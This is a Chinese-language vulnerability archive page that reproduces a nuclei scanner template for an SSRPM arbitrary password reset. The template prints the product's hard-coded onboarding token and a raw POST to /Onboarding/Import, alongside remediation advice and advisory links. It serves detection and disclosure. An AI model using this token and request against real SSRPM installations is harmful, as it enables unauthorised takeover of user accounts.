---
title: 'ssrpm-arbitrary-password-reset: SSRPM - Arbitary Password Reset on Default Client Interface Installation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: ssrpm
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/ssrpm-arbitrary-password-reset.yaml
biupoc_url: https://poc.biu.life/ti/DFn8k6idHYqoEEtVBSv4iMBc_7SvS61z7GXIbVANBxo1heyu6QD7bFyMUzMUpyC4fE8EmnkiaN6gW6J6p41QKCHoObB1sqK_tm3Uz9S3Wc3dvoTYFVemBESrb9lQc_BXV7ejGsaeYGHFJqe7kyLMVA
references:
- https://synacktiv.com/advisories/ssrpm-arbitrary-password-reset-on-default-client-web-interface-installation
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/ssrpm-arbitrary-password-reset.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/10214
- https://www.linkedin.com/posts/synacktiv_ssrpm-arbitrary-password-reset-on-default-activity-7209155807735640065-ZZ2J
- https://s4e.io/tools/ssrpm-security-misconfiguration-scanner
---

# ssrpm-arbitrary-password-reset: SSRPM - Arbitary Password Reset on Default Client Interface Installation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/DFn8k6idHYqoEEtVBSv4iMBc_7SvS61z7GXIbVANBxo1heyu6QD7bFyMUzMUpyC4fE8EmnkiaN6gW6J6p41QKCHoObB1sqK_tm3Uz9S3Wc3dvoTYFVemBESrb9lQc_BXV7ejGsaeYGHFJqe7kyLMVA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ssrpm
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The default installation of the Client Web Interface, which is provided alongside the COM SSRPM service, defines a hard-coded secret token for the Import endpoint. This endpoint allows registering new accounts or overwriting existing onboarding data for an arbitrary account, which ultimately allows changing the password of an arbitrary account.

## PoC

```yaml
id: ssrpm-arbitrary-password-reset

info:
  name: SSRPM - Arbitary Password Reset on Default Client Interface Installation
  author: vince-isec
  severity: high
  description: |
    The default installation of the Client Web Interface, which is provided alongside the COM SSRPM service, defines a hard-coded secret token for the Import endpoint. This endpoint allows registering new accounts or overwriting existing onboarding data for an arbitrary account, which ultimately allows changing the password of an arbitrary account.
  remediation: Set a new and random value to the OnboardingToken setting. Install the new version of SSRPM and its web interface.
  reference:
    - https://www.synacktiv.com/advisories/ssrpm-arbitrary-password-reset-on-default-client-web-interface-installation
  metadata:
    shodan-query: http.favicon.hash:-916902413
    max-request: 1
    verified: true
  tags: ssrpm,intrusive,vuln

variables:
  string: "{{to_lower(rand_text_alpha(5))}}"

http:
  - raw:
      - |
        POST /Onboarding/Import HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        OnboardingToken=7e30bebc-d17c-4833-98b6-d4c09e076b24&Action={{string}}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"ErrorCode":-55'
          - '"Success":false'
        condition: and

      - type: word
        part: content_type
        words:
          - 'application/json'

      - type: status
        status:
          - 200

    extractors:
      - type: kval
        kval:
          - string
# digest: 490a00463044022039a643e973cce3056192423e3b4968f3a2679cb4766bd269ca49cb98d505496a02206cd214271b6c5952222149e19b93ddc8d3b084309673632592ffaa33b1d561c6:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ssrpm-arbitrary-password-reset-ssrpm-arbitary-password-reset-on-default-client-interface-i.yaml`](../../pocs/2025/2025_ssrpm-arbitrary-password-reset-ssrpm-arbitary-password-reset-on-default-client-interface-i.yaml)


## 参考链接

- https://synacktiv.com/advisories/ssrpm-arbitrary-password-reset-on-default-client-web-interface-installation
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/ssrpm-arbitrary-password-reset.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/10214
- https://www.linkedin.com/posts/synacktiv_ssrpm-arbitrary-password-reset-on-default-activity-7209155807735640065-ZZ2J
- https://s4e.io/tools/ssrpm-security-misconfiguration-scanner
